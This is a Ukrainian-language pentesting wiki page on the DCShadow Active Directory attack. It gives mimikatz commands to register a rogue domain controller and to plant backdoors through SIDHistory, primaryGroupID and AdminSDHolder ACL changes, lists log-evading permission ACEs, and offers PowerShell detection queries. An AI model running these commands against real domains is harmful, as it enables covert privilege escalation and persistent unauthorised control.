# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Основна інформація

Він реєструє **новий контролер домену** в AD і використовує його, щоб **надсилати атрибути** (SIDHistory, SPN тощо) для вказаних об’єктів **без** створення будь-яких **журналів** щодо **змін**. Потрібні привілеї **адміністратора домену (DA)** та перебування в **кореневому домені**.\
Зверніть увагу: якщо використовувати неправильні дані, у журналах з’являться дуже непривабливі записи.<sup>[[2]](#references)</sup>

Для виконання атаки потрібні два екземпляри mimikatz. Один із них запустить сервери RPC із привілеями SYSTEM (тут потрібно вказати зміни, які ви хочете виконати), а другий екземпляр використовуватиметься для надсилання значень:

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

Зверніть увагу, що **`elevate::token`** не працюватиме в сеансі `mimikatz1`, оскільки ця команда підвищує привілеї потоку, а нам потрібно підвищити **привілей процесу**.\
Також можна вибрати об’єкт «LDAP»: `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

Зміни можна внести з облікового запису DA або від імені користувача з такими мінімальними дозволами:

- Для **об’єкта домену**:
  - _DS-Install-Replica_ (додавання/видалення репліки в домені)
  - _DS-Replication-Manage-Topology_ (керування топологією реплікації)
  - _DS-Replication-Synchronize_ (синхронізація реплікації)
- Для **об’єкта Sites** (і його дочірніх об’єктів) у **контейнері Configuration**:
  - _Створення дочірнього елемента та видалення дочірнього елемента_
- Для об’єкта **комп’ютера, зареєстрованого як DC**:
  - _WriteProperty_ (не Write)
- Для **цільового об’єкта**:
  - _WriteProperty_ (не Write)

Щоб надати ці привілеї користувачу без відповідних прав, можна скористатися [**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1) (зауважте, що це залишить деякі записи в журналах). Це значно суворіше обмеження, ніж привілеї DA.\
Наприклад: `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` Це означає, що ім’я користувача _**student1**_ , коли він увійшов у систему на комп’ютері _**mcorp-student1**_ , має дозволи DCShadow для об’єкта _**root1user**_.

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>Використання DCShadow для створення бекдорів

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>Зловживання основною групою, прогалини в переліку та виявленні

- `primaryGroupID` — це окремий атрибут, не пов’язаний зі списком груп `member`. DCShadow/DSInternals можуть записати його безпосередньо (наприклад, установити `primaryGroupID=512` для **Адміністраторів домену**) без контролю з боку LSASS на комп’ютері, але AD все одно **переміщує** користувача: зміна PGID завжди вилучає його з попередньої основної групи (так само для будь-якої цільової групи), тому зберегти членство в попередній основній групі не вдасться.<sup>[[1]](#references)</sup>
- Стандартні інструменти не дозволяють вилучити користувача з його поточної основної групи (`ADUC`, `Remove-ADGroupMember`), тому для зміни PGID зазвичай потрібен прямий запис у каталог (DCShadow/`Set-ADDBPrimaryGroup`).
- Звіти про членство суперечливі:
  - **Враховують** учасників, доданих через основну групу: `Get-ADGroupMember "Domain Admins"`, `net group "Domain Admins"`, ADUC/Admin Center.
  - **Не враховують** учасників, доданих через основну групу: `Get-ADGroup "Domain Admins" -Properties member`, перегляд атрибута `member` в ADSI Edit, `Get-ADUser <user> -Properties memberOf`.
- Рекурсивні перевірки можуть пропускати учасників основної групи, якщо **сама основна група вкладена в іншу** (наприклад, PGID користувача вказує на вкладену групу в складі Domain Admins); `Get-ADGroupMember -Recursive` або рекурсивні фільтри LDAP не повертатимуть такого користувача, якщо під час рекурсії явно не враховуються основні групи.
- Маніпуляції з DACL: зловмисники можуть **заборонити читання властивості** `primaryGroupID` користувача (або атрибута групи `member` для груп, не захищених AdminSDHolder), приховавши фактичне членство від більшості запитів PowerShell; `net group` усе одно визначить членство. У групах, захищених AdminSDHolder, такі заборони буде скинуто.

Приклади виявлення та моніторингу:

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

Перевіряйте привілейовані групи, порівнюючи результати `Get-ADGroupMember` з `Get-ADGroup -Properties member` або ADSI Edit, щоб виявляти розбіжності, спричинені `primaryGroupID` або прихованими атрибутами.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception — надання дозволів DCShadow за допомогою DCShadow (без журналів про зміну дозволів)

Потрібно додати наведені нижче ACE з SID нашого користувача наприкінці:<sup>[[2]](#references)</sup>

- До об’єкта домену:
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- До об’єкта комп’ютера зловмисника: `(A;;WP;;;UserSID)`
- До об’єкта цільового користувача: `(A;;WP;;;UserSID)`
- До об’єкта Sites у контейнері Configuration: `(A;CI;CCDC;;;UserSID)`

Щоб отримати поточний ACE об’єкта: `(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

У цьому випадку потрібно внести **кілька змін**, а не лише одну. У **сеансі mimikatz1** (RPC-сервер) використовуйте параметр **`/stack` для кожної зміни**. Потім потрібно лише один раз виконати **`/push`** , щоб застосувати всі зміни, накопичені на шахрайському сервері.

[**Докладніше про DCShadow на ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [TrustedSec — пригоди з основною групою: поведінка, звітування та експлуатація](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [Опис DCShadow на ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
